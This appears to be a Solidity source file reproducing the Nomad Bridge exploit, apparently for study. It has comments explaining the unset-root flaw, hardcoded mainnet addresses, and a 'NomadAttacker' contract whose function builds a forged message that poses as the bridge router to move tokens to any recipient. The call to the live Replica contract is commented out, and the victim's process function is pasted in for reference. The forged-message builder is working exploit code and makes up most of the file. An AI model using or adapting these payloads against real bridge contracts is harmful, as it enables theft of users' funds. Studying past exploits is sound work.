// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

// import "@openzeppelin/contracts/interfaces/IERC20.sol";
import "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import "@uniswap-v2-core/contracts/interfaces/IUniswapV2Pair.sol";
import "@uniswap-v3-periphery/contracts/interfaces/ISwapRouter.sol";
import { Test, console } from "forge-std/Test.sol";

interface IReplica {
   function process(bytes memory _message) external returns (bool _success);
}
// Ok so my understanding of the exploit is that the Nomad Bridge people initialized the Replica contract and didn't pass a committed/ trusted root, and since in solidity/ EVM having no variable assignment (root, uint256, address, etc) doesn't return NULL but a 0 value (or 0x00 in this case),
// the 0x00 becomes the root. So if a message was not verified (i.e. it didn't have a comittedRoot)- its root would be 0x00, which is the same as the initialized root, so the message would be considered verified and processed - allowing anyone to pass any message
// Man I don't know how somone could figure this out but couldn't figure out how to actually make an exploit contract. Pretty sure the initial attacker was just sending Tx's manually
//Tx Hash: https://etherscan.io/tx/0xa5fe9d044e4f3e5aa5bc4c0709333cd2190cba0f4e7f16bcf73f49f83e4a5460
contract NomadAttacker {

    address nomadRouter = 0xD3dfD3eDe74E0DCEBC1AA685e151332857efCe2d;

    address nomadBridge = 0x88A69B4E698A4B090DF6CF5Bd7B2D47325Ad30A3;

    address nomadReplica = 0x5D94309E5a0090b165FA4181519701637B6DAEBA;

    uint32 constant HOME_CHAIN = 0x6265616d; // "beam" in hex
    uint32 constant DESTINATION_CHAIN = 0x657468; // "eth" in hex

    constructor() {}

    //This is following the format of the Process function in the Replica contract - not a lot of solidty code but it took awhile to understand this
    function generatePayload(address recipient, address token, uint256 amount) external returns (bytes memory payload) {
        bytes memory payload = abi.encodePacked(
            uint32(HOME_CHAIN),                      // Home chain
            uint256(uint160(nomadRouter)),          // Sender - FAKING AS THE ROUTER
            uint32(0),                               // Nonce
            uint32(DESTINATION_CHAIN),                // Destination chain (Ethereum)
            uint256(uint160(nomadBridge)),            // Recipient bridge
            uint32(DESTINATION_CHAIN),                // Token domain (Ethereum)
            uint256(uint160(token)),                  // Token ID (e.g. WBTC)
            uint8(0x3),                              // Transfer type
            uint256(uint160(recipient)),              // Transfer recipient
            uint256(amount),                         // Amount
            uint256(0)                               // Optional: token details hash
        );
        // console.logBytes(payload);
        // processTest(payload);

        // IReplica(nomadReplica).process(payload);
        return payload;
    }

}



/** 
 * @dev Replica contract's process function so I don't have to keep finding this tab in my browser
 */
// function process(bytes memory _message) public returns (bool _success) {
//        // ensure message was meant for this domain
//        bytes29 _m = _message.ref(0);
//        require(_m.destination() == localDomain, "!destination");
//        // ensure message has been proven
//        bytes32 _messageHash = _m.keccak();
//        require(acceptableRoot(messages[_messageHash]), "!proven");
//        // check re-entrancy guard
//        require(entered == 1, "!reentrant");
//        entered = 0;
//        // update message status as processed
//        messages[_messageHash] = LEGACY_STATUS_PROCESSED;
//        // call handle function
//        IMessageRecipient(_m.recipientAddress()).handle(
//            _m.origin(),
//            _m.nonce(),
//            _m.sender(),
//            _m.body().clone()
//        );
//        // emit process results
//        emit Process(_messageHash, true, "");
//        // reset re-entrancy guard
//        entered = 1;
//        // return true
//        return true;
//    }
